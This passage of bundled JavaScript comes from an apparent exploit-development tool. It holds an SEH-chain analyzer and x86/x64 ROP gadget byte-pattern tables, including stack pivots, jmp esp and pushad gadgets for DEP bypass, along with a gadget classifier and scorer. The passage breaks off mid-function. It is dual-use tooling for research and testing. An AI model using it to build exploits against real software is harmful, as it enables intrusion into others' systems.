            aslr: (_a = module == null ? void 0 : module.aslr) != null ? _a : "unknown",
            safeSeh: (_b = module == null ? void 0 : module.safeseh) != null ? _b : "unknown",
            end,
            brokenNext,
            integrity,
            candidate,
            assessment
          });
        }
        section("SEH Chain");
        table(
          [
            { key: "depth", header: "#", width: 2 },
            { key: "node", header: "Node", width: 10 },
            { key: "next", header: "Next", width: 10 },
            { key: "handler", header: "Handler", width: 10 },
            { key: "target", header: "Module+Offset", width: 24 },
            { key: "safeseh", header: "SafeSEH", width: 8 },
            { key: "aslr", header: "ASLR", width: 8 },
            { key: "executable", header: "Exec", width: 7 },
            { key: "espDelta", header: "ESP Delta", width: 10 },
            { key: "integrity", header: "Integrity", width: 11 },
            { key: "assessment", header: "Assessment", width: 10 }
          ],
          rows
        );
        if (walk.warning) {
          warn(walk.warning);
        }
        if (walk.stoppedAtGuard) {
          warn("SEH walk stopped at guard limit (64 entries).");
        }
        whyItMatters("The chain identifies overwritten frames, ESP-relative offsets, and handlers protected by SafeSEH or ASLR.");
        return {
          command: "seh",
          args: options,
          success: true,
          findings,
          warnings: [
            ...walk.warning ? [walk.warning] : [],
            ...walk.stoppedAtGuard ? ["SEH walk stopped at guard limit (64 entries)."] : []
          ],
          errors: []
        };
      }
    };
  }

  // src/logic/instruction_validation.ts
  var KNOWN_PATTERNS = [
    // plain ret — useful as a RET-slide dispatcher in PUSHAD DEP-bypass chains
    { name: "ret", bytes: [195], mnemonic: "ret" },
    // pop-register ; ret — all 8 general-purpose registers
    { name: "pop_eax_ret", bytes: [88, 195], mnemonic: "pop eax ; ret" },
    { name: "pop_ecx_ret", bytes: [89, 195], mnemonic: "pop ecx ; ret" },
    { name: "pop_edx_ret", bytes: [90, 195], mnemonic: "pop edx ; ret" },
    { name: "pop_ebx_ret", bytes: [91, 195], mnemonic: "pop ebx ; ret" },
    { name: "pop_esp_ret", bytes: [92, 195], mnemonic: "pop esp ; ret" },
    { name: "pop_ebp_ret", bytes: [93, 195], mnemonic: "pop ebp ; ret" },
    { name: "pop_esi_ret", bytes: [94, 195], mnemonic: "pop esi ; ret" },
    { name: "pop_edi_ret", bytes: [95, 195], mnemonic: "pop edi ; ret" },
    // Stack pivots
    { name: "push_esp_ret", bytes: [84, 195], mnemonic: "push esp ; ret" },
    { name: "leave_ret", bytes: [201, 195], mnemonic: "leave ; ret" },
    { name: "xchg_eax_esp_ret", bytes: [148, 195], mnemonic: "xchg eax, esp ; ret" },
    { name: "xchg_ecx_esp_ret", bytes: [135, 204, 195], mnemonic: "xchg ecx, esp ; ret" },
    { name: "xchg_edx_esp_ret", bytes: [135, 212, 195], mnemonic: "xchg edx, esp ; ret" },
    { name: "xchg_ebx_esp_ret", bytes: [135, 220, 195], mnemonic: "xchg ebx, esp ; ret" },
    { name: "xchg_esi_esp_ret", bytes: [135, 244, 195], mnemonic: "xchg esi, esp ; ret" },
    { name: "xchg_edi_esp_ret", bytes: [135, 252, 195], mnemonic: "xchg edi, esp ; ret" },
    { name: "xchg_ebp_esp_ret", bytes: [135, 236, 195], mnemonic: "xchg ebp, esp ; ret" },
    { name: "mov_esp_ebp_ret", bytes: [139, 229, 195], mnemonic: "mov esp, ebp ; ret" },
    { name: "mov_esp_eax_ret", bytes: [137, 196, 195], mnemonic: "mov esp, eax ; ret" },
    // Direct register jumps — primary shellcode dispatch gadgets
    { name: "jmp_esp", bytes: [255, 228], mnemonic: "jmp esp" },
    { name: "call_esp", bytes: [255, 212], mnemonic: "call esp" },
    { name: "jmp_eax", bytes: [255, 224], mnemonic: "jmp eax" },
    { name: "call_eax", bytes: [255, 208], mnemonic: "call eax" },
    // inc reg ; ret — one-byte x86 encodings (0x40–0x47)
    { name: "inc_eax_ret", bytes: [64, 195], mnemonic: "inc eax ; ret" },
    { name: "inc_ecx_ret", bytes: [65, 195], mnemonic: "inc ecx ; ret" },
    { name: "inc_edx_ret", bytes: [66, 195], mnemonic: "inc edx ; ret" },
    { name: "inc_ebx_ret", bytes: [67, 195], mnemonic: "inc ebx ; ret" },
    { name: "inc_esp_ret", bytes: [68, 195], mnemonic: "inc esp ; ret" },
    { name: "inc_ebp_ret", bytes: [69, 195], mnemonic: "inc ebp ; ret" },
    { name: "inc_esi_ret", bytes: [70, 195], mnemonic: "inc esi ; ret" },
    { name: "inc_edi_ret", bytes: [71, 195], mnemonic: "inc edi ; ret" },
    // dec reg ; ret — one-byte x86 encodings (0x48–0x4F)
    { name: "dec_eax_ret", bytes: [72, 195], mnemonic: "dec eax ; ret" },
    { name: "dec_ecx_ret", bytes: [73, 195], mnemonic: "dec ecx ; ret" },
    { name: "dec_edx_ret", bytes: [74, 195], mnemonic: "dec edx ; ret" },
    { name: "dec_ebx_ret", bytes: [75, 195], mnemonic: "dec ebx ; ret" },
    { name: "dec_esp_ret", bytes: [76, 195], mnemonic: "dec esp ; ret" },
    { name: "dec_ebp_ret", bytes: [77, 195], mnemonic: "dec ebp ; ret" },
    { name: "dec_esi_ret", bytes: [78, 195], mnemonic: "dec esi ; ret" },
    { name: "dec_edi_ret", bytes: [79, 195], mnemonic: "dec edi ; ret" },
    // neg reg ; ret — opcode F7 /3 (ModRM D8–DF)
    { name: "neg_eax_ret", bytes: [247, 216, 195], mnemonic: "neg eax ; ret" },
    { name: "neg_ecx_ret", bytes: [247, 217, 195], mnemonic: "neg ecx ; ret" },
    { name: "neg_edx_ret", bytes: [247, 218, 195], mnemonic: "neg edx ; ret" },
    { name: "neg_ebx_ret", bytes: [247, 219, 195], mnemonic: "neg ebx ; ret" },
    { name: "neg_esp_ret", bytes: [247, 220, 195], mnemonic: "neg esp ; ret" },
    { name: "neg_ebp_ret", bytes: [247, 221, 195], mnemonic: "neg ebp ; ret" },
    { name: "neg_esi_ret", bytes: [247, 222, 195], mnemonic: "neg esi ; ret" },
    { name: "neg_edi_ret", bytes: [247, 223, 195], mnemonic: "neg edi ; ret" },
    // pushad ; ret — push all 8 GP regs (PUSHAD VirtualProtect DEP bypass technique)
    { name: "pushad_ret", bytes: [96, 195], mnemonic: "pushad ; ret" }
  ];
  var X64_PATTERNS = [
    { name: "ret", bytes: [195], mnemonic: "ret" },
    { name: "pop_rax_ret", bytes: [88, 195], mnemonic: "pop rax ; ret" },
    { name: "pop_rcx_ret", bytes: [89, 195], mnemonic: "pop rcx ; ret" },
    { name: "pop_rdx_ret", bytes: [90, 195], mnemonic: "pop rdx ; ret" },
    { name: "pop_rbx_ret", bytes: [91, 195], mnemonic: "pop rbx ; ret" },
    { name: "pop_rsp_ret", bytes: [92, 195], mnemonic: "pop rsp ; ret" },
    { name: "pop_rbp_ret", bytes: [93, 195], mnemonic: "pop rbp ; ret" },
    { name: "pop_rsi_ret", bytes: [94, 195], mnemonic: "pop rsi ; ret" },
    { name: "pop_rdi_ret", bytes: [95, 195], mnemonic: "pop rdi ; ret" },
    { name: "pop_r8_ret", bytes: [65, 88, 195], mnemonic: "pop r8 ; ret" },
    { name: "pop_r9_ret", bytes: [65, 89, 195], mnemonic: "pop r9 ; ret" },
    { name: "pop_r10_ret", bytes: [65, 90, 195], mnemonic: "pop r10 ; ret" },
    { name: "pop_r11_ret", bytes: [65, 91, 195], mnemonic: "pop r11 ; ret" },
    { name: "pop_r12_ret", bytes: [65, 92, 195], mnemonic: "pop r12 ; ret" },
    { name: "pop_r13_ret", bytes: [65, 93, 195], mnemonic: "pop r13 ; ret" },
    { name: "pop_r14_ret", bytes: [65, 94, 195], mnemonic: "pop r14 ; ret" },
    { name: "pop_r15_ret", bytes: [65, 95, 195], mnemonic: "pop r15 ; ret" },
    { name: "jmp_rsp", bytes: [255, 228], mnemonic: "jmp rsp" },
    { name: "call_rsp", bytes: [255, 212], mnemonic: "call rsp" },
    { name: "jmp_rax", bytes: [255, 224], mnemonic: "jmp rax" },
    { name: "call_rax", bytes: [255, 208], mnemonic: "call rax" },
    { name: "push_rsp_ret", bytes: [84, 195], mnemonic: "push rsp ; ret" },
    { name: "leave_ret", bytes: [201, 195], mnemonic: "leave ; ret" },
    { name: "xchg_rax_rsp_ret", bytes: [72, 148, 195], mnemonic: "xchg rax, rsp ; ret" },
    { name: "xchg_rcx_rsp_ret", bytes: [72, 135, 204, 195], mnemonic: "xchg rcx, rsp ; ret" },
    { name: "xchg_rdx_rsp_ret", bytes: [72, 135, 212, 195], mnemonic: "xchg rdx, rsp ; ret" },
    { name: "xchg_rbx_rsp_ret", bytes: [72, 135, 220, 195], mnemonic: "xchg rbx, rsp ; ret" },
    { name: "xchg_rbp_rsp_ret", bytes: [72, 135, 236, 195], mnemonic: "xchg rbp, rsp ; ret" },
    { name: "xchg_rsi_rsp_ret", bytes: [72, 135, 244, 195], mnemonic: "xchg rsi, rsp ; ret" },
    { name: "xchg_rdi_rsp_ret", bytes: [72, 135, 252, 195], mnemonic: "xchg rdi, rsp ; ret" },
    { name: "mov_rsp_rbp_ret", bytes: [72, 137, 236, 195], mnemonic: "mov rsp, rbp ; ret" },
    { name: "mov_rsp_rax_ret", bytes: [72, 137, 196, 195], mnemonic: "mov rsp, rax ; ret" }
  ];
  var POP_REGS = [
    { code: 88, name: "eax" },
    { code: 89, name: "ecx" },
    { code: 90, name: "edx" },
    { code: 91, name: "ebx" },
    { code: 92, name: "esp" },
    { code: 93, name: "ebp" },
    { code: 94, name: "esi" },
    { code: 95, name: "edi" }
  ];
  function buildPprPatterns() {
    const patterns = [];
    for (const first of POP_REGS) {
      for (const second of POP_REGS) {
        patterns.push({
          name: `pop_${first.name}_pop_${second.name}_ret`,
          bytes: [first.code, second.code, 195],
          mnemonic: `pop ${first.name} ; pop ${second.name} ; ret`
        });
      }
    }
    return patterns;
  }
  function buildWritePatterns() {
    const dsts = [
      { rm: 0, name: "eax" },
      { rm: 1, name: "ecx" },
      { rm: 2, name: "edx" },
      { rm: 3, name: "ebx" },
      { rm: 6, name: "esi" },
      { rm: 7, name: "edi" }
    ];
    const srcs = [
      { code: 0, name: "eax" },
      { code: 1, name: "ecx" },
      { code: 2, name: "edx" },
      { code: 3, name: "ebx" },
      { code: 4, name: "esp" },
      { code: 5, name: "ebp" },
      { code: 6, name: "esi" },
      { code: 7, name: "edi" }
    ];
    const patterns = [];
    for (const dst of dsts) {
      for (const src of srcs) {
        const modRM = src.code << 3 | dst.rm;
        patterns.push({
          name: `mov_mem_${dst.name}_${src.name}_ret`,
          bytes: [137, modRM, 195],
          mnemonic: `mov [${dst.name}], ${src.name} ; ret`
        });
      }
    }
    return patterns;
  }
  function buildReadPatterns() {
    const srcs = [
      { rm: 0, name: "eax" },
      { rm: 1, name: "ecx" },
      { rm: 2, name: "edx" },
      { rm: 3, name: "ebx" },
      { rm: 6, name: "esi" },
      { rm: 7, name: "edi" }
    ];
    const dsts = [
      { code: 0, name: "eax" },
      { code: 1, name: "ecx" },
      { code: 2, name: "edx" },
      { code: 3, name: "ebx" },
      { code: 4, name: "esp" },
      { code: 5, name: "ebp" },
      { code: 6, name: "esi" },
      { code: 7, name: "edi" }
    ];
    const patterns = [];
    for (const src of srcs) {
      for (const dst of dsts) {
        const modRM = dst.code << 3 | src.rm;
        patterns.push({
          name: `mov_${dst.name}_mem_${src.name}_ret`,
          bytes: [139, modRM, 195],
          mnemonic: `mov ${dst.name}, [${src.name}] ; ret`
        });
      }
    }
    return patterns;
  }
  function buildTransferPatterns() {
    const regs = [
      { code: 0, name: "eax" },
      { code: 1, name: "ecx" },
      { code: 2, name: "edx" },
      { code: 3, name: "ebx" },
      { code: 5, name: "ebp" },
      { code: 6, name: "esi" },
      { code: 7, name: "edi" }
    ];
    const patterns = [];
    for (const src of regs) {
      for (const dst of regs) {
        if (src.code === dst.code) continue;
        const modRM = 192 | src.code << 3 | dst.code;
        patterns.push({
          name: `mov_${dst.name}_${src.name}_ret`,
          bytes: [137, modRM, 195],
          mnemonic: `mov ${dst.name}, ${src.name} ; ret`
        });
      }
    }
    return patterns;
  }
  function buildSwapPatterns() {
    const regs = [
      { code: 0, name: "eax" },
      { code: 1, name: "ecx" },
      { code: 2, name: "edx" },
      { code: 3, name: "ebx" },
      { code: 5, name: "ebp" },
      { code: 6, name: "esi" },
      { code: 7, name: "edi" }
    ];
    const patterns = [];
    for (let i = 0; i < regs.length; i++) {
      for (let j = i + 1; j < regs.length; j++) {
        const modRM = 192 | regs[i].code << 3 | regs[j].code;
        patterns.push({
          name: `xchg_${regs[i].name}_${regs[j].name}_ret`,
          bytes: [135, modRM, 195],
          mnemonic: `xchg ${regs[i].name}, ${regs[j].name} ; ret`
        });
      }
    }
    return patterns;
  }
  var ADDITIONAL_PATTERNS = [
    // call register — remaining GP registers (eax/esp already in KNOWN_PATTERNS)
    { name: "call_ecx", bytes: [255, 209], mnemonic: "call ecx" },
    { name: "call_edx", bytes: [255, 210], mnemonic: "call edx" },
    { name: "call_ebx", bytes: [255, 211], mnemonic: "call ebx" },
    { name: "call_ebp", bytes: [255, 213], mnemonic: "call ebp" },
    { name: "call_esi", bytes: [255, 214], mnemonic: "call esi" },
    { name: "call_edi", bytes: [255, 215], mnemonic: "call edi" },
    // jmp register — remaining GP registers (eax/esp already in KNOWN_PATTERNS)
    { name: "jmp_ecx", bytes: [255, 225], mnemonic: "jmp ecx" },
    { name: "jmp_edx", bytes: [255, 226], mnemonic: "jmp edx" },
    { name: "jmp_ebx", bytes: [255, 227], mnemonic: "jmp ebx" },
    { name: "jmp_ebp", bytes: [255, 229], mnemonic: "jmp ebp" },
    { name: "jmp_esi", bytes: [255, 230], mnemonic: "jmp esi" },
    { name: "jmp_edi", bytes: [255, 231], mnemonic: "jmp edi" },
    // call [register] — memory-indirect calls (DISPATCH_CALL_MEMORY)
    { name: "call_mem_eax", bytes: [255, 16], mnemonic: "call [eax]" },
    { name: "call_mem_ecx", bytes: [255, 17], mnemonic: "call [ecx]" },
    { name: "call_mem_edx", bytes: [255, 18], mnemonic: "call [edx]" },
    { name: "call_mem_ebx", bytes: [255, 19], mnemonic: "call [ebx]" },
    { name: "call_mem_esi", bytes: [255, 22], mnemonic: "call [esi]" },
    { name: "call_mem_edi", bytes: [255, 23], mnemonic: "call [edi]" },
    // add esp, imm8 ; ret — small stack adjustments (0x04..0x7C, multiples of 4)
    { name: "add_esp_4_ret", bytes: [131, 196, 4, 195], mnemonic: "add esp, 0x04 ; ret" },
    { name: "add_esp_8_ret", bytes: [131, 196, 8, 195], mnemonic: "add esp, 0x08 ; ret" },
    { name: "add_esp_c_ret", bytes: [131, 196, 12, 195], mnemonic: "add esp, 0x0C ; ret" },
    { name: "add_esp_10_ret", bytes: [131, 196, 16, 195], mnemonic: "add esp, 0x10 ; ret" },
    { name: "add_esp_14_ret", bytes: [131, 196, 20, 195], mnemonic: "add esp, 0x14 ; ret" },
    { name: "add_esp_18_ret", bytes: [131, 196, 24, 195], mnemonic: "add esp, 0x18 ; ret" },
    { name: "add_esp_1c_ret", bytes: [131, 196, 28, 195], mnemonic: "add esp, 0x1C ; ret" },
    { name: "add_esp_20_ret", bytes: [131, 196, 32, 195], mnemonic: "add esp, 0x20 ; ret" },
    { name: "add_esp_24_ret", bytes: [131, 196, 36, 195], mnemonic: "add esp, 0x24 ; ret" },
    { name: "add_esp_28_ret", bytes: [131, 196, 40, 195], mnemonic: "add esp, 0x28 ; ret" },
    { name: "add_esp_2c_ret", bytes: [131, 196, 44, 195], mnemonic: "add esp, 0x2C ; ret" },
    { name: "add_esp_30_ret", bytes: [131, 196, 48, 195], mnemonic: "add esp, 0x30 ; ret" },
    // xor reg, reg ; ret — zero register via self-XOR (opcode 31/33)
    { name: "xor_eax_eax_ret", bytes: [49, 192, 195], mnemonic: "xor eax, eax ; ret" },
    { name: "xor_ecx_ecx_ret", bytes: [49, 201, 195], mnemonic: "xor ecx, ecx ; ret" },
    { name: "xor_edx_edx_ret", bytes: [49, 210, 195], mnemonic: "xor edx, edx ; ret" },
    { name: "xor_ebx_ebx_ret", bytes: [49, 219, 195], mnemonic: "xor ebx, ebx ; ret" },
    { name: "xor_esi_esi_ret", bytes: [51, 246, 195], mnemonic: "xor esi, esi ; ret" },
    { name: "xor_edi_edi_ret", bytes: [51, 255, 195], mnemonic: "xor edi, edi ; ret" }
  ];
  var ALL_PATTERNS = [
    ...KNOWN_PATTERNS,
    ...buildPprPatterns(),
    ...buildWritePatterns(),
    ...buildReadPatterns(),
    ...buildTransferPatterns(),
    ...buildSwapPatterns(),
    ...ADDITIONAL_PATTERNS
  ];
  function sameBytes(left, right) {
    if (left.length !== right.length) {
      return false;
    }
    for (let i = 0; i < left.length; i += 1) {
      if (left[i] !== right[i]) {
        return false;
      }
    }
    return true;
  }
  function knownPatterns() {
    return ALL_PATTERNS;
  }
  function knownPatternsForPointerSize(pointerSize) {
    return pointerSize === 8 ? X64_PATTERNS : ALL_PATTERNS;
  }
  function validateInstructionCandidate(candidateBytes, executable, moduleBacked) {
    const matched = ALL_PATTERNS.find((pattern) => sameBytes(candidateBytes, pattern.bytes));
    return {
      flags: {
        executable,
        moduleBacked,
        decoded: matched !== void 0,
        mnemonicMatch: matched !== void 0,
        badcharSafe: true
      },
      mnemonic: matched == null ? void 0 : matched.mnemonic
    };
  }
  function validateInstructionCandidateForPointerSize(candidateBytes, executable, moduleBacked, pointerSize) {
    const patterns = knownPatternsForPointerSize(pointerSize);
    const matched = patterns.find((pattern) => sameBytes(candidateBytes, pattern.bytes));
    return {
      flags: {
        executable,
        moduleBacked,
        decoded: matched !== void 0,
        mnemonicMatch: matched !== void 0,
        badcharSafe: true
      },
      mnemonic: matched == null ? void 0 : matched.mnemonic
    };
  }

  // src/rop/types.ts
  var ROP_SCHEMA_VERSION = "v1";

  // src/semantics/canonicalize.ts
  function normalizeHexImmediate(value) {
    const trimmed = value.trim().toLowerCase();
    if (!trimmed) {
      return trimmed;
    }
    if (/^0x[0-9a-f]+$/.test(trimmed)) {
      return `0x${trimmed.slice(2).replace(/^0+/, "") || "0"}`;
    }
    if (/^-?\d+$/.test(trimmed)) {
      const num = Number.parseInt(trimmed, 10);
      if (Number.isFinite(num)) {
        const normalized = (num >>> 0).toString(16);
        return `0x${normalized}`;
      }
    }
    return trimmed;
  }
  function normalizeOperand(text) {
    let value = text.trim().toLowerCase();
    value = value.replace(/\s+/g, " ");
    value = value.replace(/\[\s+/g, "[");
    value = value.replace(/\s+\]/g, "]");
    value = value.replace(/\s*,\s*/g, ", ");
    value = value.replace(/\s*\+\s*/g, "+");
    value = value.replace(/\s*-\s*/g, "-");
    return value;
  }
  function parseInstructionText(text) {
    const cleaned = text.trim().replace(/;+\s*$/, "").trim();
    if (!cleaned) {
      return { mnemonic: "", operands: [] };
    }
    const firstSpace = cleaned.indexOf(" ");
    const rawMnemonic = (firstSpace >= 0 ? cleaned.slice(0, firstSpace) : cleaned).trim().toLowerCase();
    const remainder = firstSpace >= 0 ? cleaned.slice(firstSpace + 1).trim() : "";
    if (!remainder) {
      return { mnemonic: rawMnemonic, operands: [] };
    }
    const operands = remainder.split(",").map((operand) => normalizeOperand(operand)).filter((operand) => operand.length > 0).map((operand) => operand.replace(/\b(?:byte|word|dword|qword)\s+ptr\b/g, (match) => match.toLowerCase()));
    return { mnemonic: rawMnemonic, operands };
  }
  function normalizeInstructionText(text) {
    const { mnemonic, operands } = parseInstructionText(text);
    if (!mnemonic) {
      return "";
    }
    const normalizedMnemonic = mnemonic === "retn" ? "ret" : mnemonic;
    const normalizedOperands = operands.map((operand) => {
      if (normalizedMnemonic === "ret" && operand.length > 0) {
        return normalizeHexImmediate(operand);
      }
      return normalizeHexImmediate(operand);
    });
    return normalizedOperands.length > 0 ? `${normalizedMnemonic} ${normalizedOperands.join(", ")}` : normalizedMnemonic;
  }
  function parseInstruction(text) {
    const normalizedText = normalizeInstructionText(text);
    const { mnemonic, operands } = parseInstructionText(text);
    const normalizedMnemonic = mnemonic === "retn" ? "ret" : mnemonic;
    return {
      originalText: text.trim(),
      normalizedText,
      mnemonic: normalizedMnemonic,
      operands: operands.map((operand) => normalizeHexImmediate(operand))
    };
  }
  function canonicalizeInstruction(instruction) {
    const operands = instruction.operands.map((operand) => normalizeHexImmediate(operand)).join(", ");
    return operands.length > 0 ? `${instruction.mnemonic.toLowerCase()} ${operands}` : instruction.mnemonic.toLowerCase();
  }
  function canonicalizeInstructionSequence(sequence) {
    return sequence.instructions.map((instruction) => canonicalizeInstruction(instruction)).join(" | ");
  }
  function canonicalizeTextSequence(text) {
    return text.split(";").map((part) => part.trim()).filter((part) => part.length > 0).map((part) => normalizeInstructionText(part)).join(" | ");
  }

  // src/semantics/registers.ts
  var X86_REGISTERS = ["eax", "ecx", "edx", "ebx", "esp", "ebp", "esi", "edi"];
  var X64_REGISTERS = [
    "rax",
    "rcx",
    "rdx",
    "rbx",
    "rsp",
    "rbp",
    "rsi",
    "rdi",
    "r8",
    "r9",
    "r10",
    "r11",
    "r12",
    "r13",
    "r14",
    "r15"
  ];
  function canonicalRegisters(arch) {
    return arch === "x64" ? X64_REGISTERS : X86_REGISTERS;
  }
  function archForPointerSize(pointerSize) {
    return pointerSize === 8 ? "x64" : "x86";
  }
  var X86_FULL = {
    eax: "eax",
    ecx: "ecx",
    edx: "edx",
    ebx: "ebx",
    esp: "esp",
    ebp: "ebp",
    esi: "esi",
    edi: "edi"
  };
  var X64_FULL = {
    rax: "rax",
    eax: "rax",
    rcx: "rcx",
    ecx: "rcx",
    rdx: "rdx",
    edx: "rdx",
    rbx: "rbx",
    ebx: "rbx",
    rsp: "rsp",
    esp: "rsp",
    rbp: "rbp",
    ebp: "rbp",
    rsi: "rsi",
    esi: "rsi",
    rdi: "rdi",
    edi: "rdi",
    r8: "r8",
    r8d: "r8",
    r9: "r9",
    r9d: "r9",
    r10: "r10",
    r10d: "r10",
    r11: "r11",
    r11d: "r11",
    r12: "r12",
    r12d: "r12",
    r13: "r13",
    r13d: "r13",
    r14: "r14",
    r14d: "r14",
    r15: "r15",
    r15d: "r15"
  };
  function registerOperand(token, arch) {
    const t = token.trim().toLowerCase();
    return (arch === "x64" ? X64_FULL : X86_FULL)[t];
  }
  var X86_BYTE_PARENTS = {
    al: "eax",
    ah: "eax",
    cl: "ecx",
    ch: "ecx",
    dl: "edx",
    dh: "edx",
    bl: "ebx",
    bh: "ebx"
  };
  var X64_BYTE_PARENTS = {
    al: "rax",
    ah: "rax",
    cl: "rcx",
    ch: "rcx",
    dl: "rdx",
    dh: "rdx",
    bl: "rbx",
    bh: "rbx",
    spl: "rsp",
    bpl: "rbp",
    sil: "rsi",
    dil: "rdi",
    r8b: "r8",
    r9b: "r9",
    r10b: "r10",
    r11b: "r11",
    r12b: "r12",
    r13b: "r13",
    r14b: "r14",
    r15b: "r15"
  };
  function byteRegisterParent(token, arch) {
    const t = token.trim().toLowerCase();
    return (arch === "x64" ? X64_BYTE_PARENTS : X86_BYTE_PARENTS)[t];
  }
  function registersInMemoryExpression(text, arch) {
    var _a;
    const inner = (_a = text.toLowerCase().match(/\[([^\]]+)\]/)) == null ? void 0 : _a[1];
    if (!inner) return [];
    const result3 = [];
    for (const token of inner.split(/[^a-z0-9]+/)) {
      const reg = registerOperand(token, arch);
      if (reg && !result3.includes(reg)) result3.push(reg);
    }
    return result3;
  }

  // src/rop/classifier.ts
  function archOf(semantic) {
    return "rsp" in semantic.summary.registerTransforms ? "x64" : "x86";
  }
  function stackPointerOf(arch) {
    return arch === "x64" ? "rsp" : "esp";
  }
  function isRegisterToken(token, arch) {
    return arch === "x64" ? registerOperand(token, "x64") !== void 0 : /^[a-z]{3}$/.test(token);
  }
  function hasExactFlow(semantic, kind) {
    return semantic.summary.flowEffects.values.exact.has(kind);
  }
  var ARITHMETIC_MNEMONICS = /* @__PURE__ */ new Set(["add", "sub", "inc", "dec", "neg", "xor", "adc", "sbb", "or", "and", "not"]);
  function zeroedRegisters(semantic) {
    const zeroed = [];
    for (const [register2, expr] of Object.entries(semantic.summary.registerTransforms)) {
      if (expr.kind === "constant" && expr.value === 0) {
        zeroed.push(register2);
      }
    }
    return zeroed;
  }
  function pivotsStack(semantic, sp) {
    const esp = semantic.summary.registerTransforms[sp];
    return (esp == null ? void 0 : esp.kind) === "affine" && esp.base !== sp && esp.base !== "none";
  }
  function isLoadRegister(step, sp, arch) {
    if (!step.supported) {
      return void 0;
    }
    if (step.instruction.mnemonic === "pop" && step.instruction.operands.length === 1) {
      const register2 = step.instruction.operands[0].trim().toLowerCase();
      return register2 === sp ? void 0 : register2;
    }
    if (step.instruction.mnemonic === "mov" && step.instruction.operands.length === 2) {
      const left = step.instruction.operands[0].trim().toLowerCase();
      const right = step.instruction.operands[1].trim().toLowerCase();
      if (isRegisterToken(left, arch) && isRegisterToken(right, arch) && left !== right && left !== sp) {
        return left;
      }
    }
    return void 0;
  }
  function adjustsStackExplicitly(step, sp) {
    var _a;
    const ins = step.instruction;
    const destination = (_a = ins.operands[0]) == null ? void 0 : _a.trim().toLowerCase();
    if ((ins.mnemonic === "add" || ins.mnemonic === "sub") && destination === sp) {
      return true;
    }
    return ins.mnemonic === "ret" && ins.operands.length >= 1;
  }
  function addCategory(categories, reasonList, category, rule, message, evidence) {
    categories.add(category);
    reasonList.push({ rule, message, evidence });
  }
  function buildEvidenceFromSemantic(semantic) {
    return semantic.instructionSemantics.flatMap((step) => step.evidence.length > 0 ? step.evidence : [step.instruction.normalizedText]);
  }
  function classifySemanticSequence(semantic) {
    const categories = /* @__PURE__ */ new Set();
    const reasons = [];
    const evidence = buildEvidenceFromSemantic(semantic);
    const arch = archOf(semantic);
    const sp = stackPointerOf(arch);
    if (hasExactFlow(semantic, "RETURN")) {
      addCategory(categories, reasons, "RETURN", "return-flow", "gadget returns control to the stack", evidence);
    }
    if (hasExactFlow(semantic, "CALL") || hasExactFlow(semantic, "JUMP")) {
      addCategory(categories, reasons, "FLOW_TRANSFER", "flow-transfer", "gadget transfers control flow", evidence);
    }
    for (const zeroReg of zeroedRegisters(semantic)) {
      addCategory(categories, reasons, "ZERO_REGISTER", "zero-register", `net-zeroes ${zeroReg}`, evidence);
    }
    for (const step of semantic.instructionSemantics) {
      const text = canonicalizeInstruction(step.instruction);
      const loadRegister = isLoadRegister(step, sp, arch);
      if (loadRegister) {
        if (semantic.instructionSemantics.length === 1 || semantic.instructionSemantics.every((item) => item.supported)) {
          addCategory(categories, reasons, "LOAD_REGISTER", "load-register", `loads ${loadRegister}`, [text]);
        }
      }
      if (adjustsStackExplicitly(step, sp)) {
        addCategory(categories, reasons, "STACK_ADJUST", "stack-adjust", "adjusts the stack pointer by a fixed amount", [text]);
      }
      if (ARITHMETIC_MNEMONICS.has(step.instruction.mnemonic)) {
        addCategory(categories, reasons, "ARITHMETIC", "arithmetic", "performs arithmetic transformation", [text]);
      }
      if (step.instruction.mnemonic === "pop" && step.instruction.operands.length > 1) {
        addCategory(categories, reasons, "MULTI_REGISTER_LOAD", "multi-load", "loads multiple registers", [text]);
      }
      if (step.instruction.mnemonic === "call" || step.instruction.mnemonic === "jmp") {
        addCategory(categories, reasons, "FLOW_TRANSFER", "explicit-flow", "explicit control-flow transfer", [text]);
      }
    }
    if (pivotsStack(semantic, sp)) {
      addCategory(categories, reasons, "STACK_PIVOT", "stack-pivot", "esp becomes based on another register", evidence);
    }
    if (semantic.instructionSemantics.some((step) => step.instruction.mnemonic === "mov" && step.instruction.operands.length === 2 && step.instruction.operands[0].includes("[") && !step.instruction.operands[1].includes("["))) {
      addCategory(categories, reasons, "MEMORY_WRITE", "memory-write", "contains a memory write", evidence);
    }
    if (semantic.instructionSemantics.some((step) => step.instruction.mnemonic === "mov" && step.instruction.operands.length === 2 && !step.instruction.operands[0].includes("[") && step.instruction.operands[1].includes("["))) {
      addCategory(categories, reasons, "MEMORY_READ", "memory-read", "contains a memory read", evidence);
    }
    return { categories: [...categories], reasons };
  }
  function canonicalizeRopGadgetId(semantic) {
    return canonicalizeInstructionSequence(semantic.instructionSequence);
  }
  function buildRopGadget(semantic) {
    const classification = classifySemanticSequence(semantic);
    return {
      schemaVersion: ROP_SCHEMA_VERSION,
      canonicalId: canonicalizeRopGadgetId(semantic),
      categories: classification.categories,
      classificationReasons: classification.reasons
    };
  }

  // src/rop/scoring.ts
  function addReason(reasons, rule, message, evidence, delta) {
    reasons.push({ rule, message: `${message} (${delta >= 0 ? "+" : ""}${delta})`, evidence });
  }
  function hasCategory(categories, category) {
    return categories.includes(category);
  }
  function scoreSemanticSequence(semantic, categories) {
    let score = 100;
    const reasons = [];
    const evidence = semantic.instructionSemantics.flatMap((step) => step.evidence.length > 0 ? step.evidence : [step.instruction.normalizedText]);
    const instructionCount = semantic.instructionSemantics.length;
    const unsupportedCount = semantic.instructionSemantics.filter((step) => !step.supported).length;
    const memoryWrites = semantic.summary.memoryWrites.values.exact.size + semantic.summary.memoryWrites.values.conservative.size;
    const memoryReads = semantic.summary.memoryReads.values.exact.size + semantic.summary.memoryReads.values.conservative.size;
    const flowTransfers = semantic.summary.flowEffects.values.exact.size;
    const sp = "rsp" in semantic.summary.registerTransforms ? "rsp" : "esp";
    const stackWrites = semantic.summary.writes.values.exact.has(sp) || semantic.summary.writes.values.conservative.has(sp);
    const exactFields = [
      semantic.summary.reads.confidence,
      semantic.summary.writes.confidence,
      semantic.summary.stackDelta.confidence,
      semantic.summary.flags.confidence,
      semantic.summary.memoryReads.confidence,
      semantic.summary.memoryWrites.confidence,
      semantic.summary.flowEffects.confidence
    ].filter((confidence) => confidence === "EXACT").length;
    score += exactFields * 5;
    if (exactFields > 0) {
      addReason(reasons, "exact-semantics", "exact semantic facts available", evidence, exactFields * 5);
    }
    if (instructionCount <= 2) {
      score += 20;
      addReason(reasons, "short-gadget", "short gadget", evidence, 20);
    } else {
      const penalty = (instructionCount - 2) * 10;
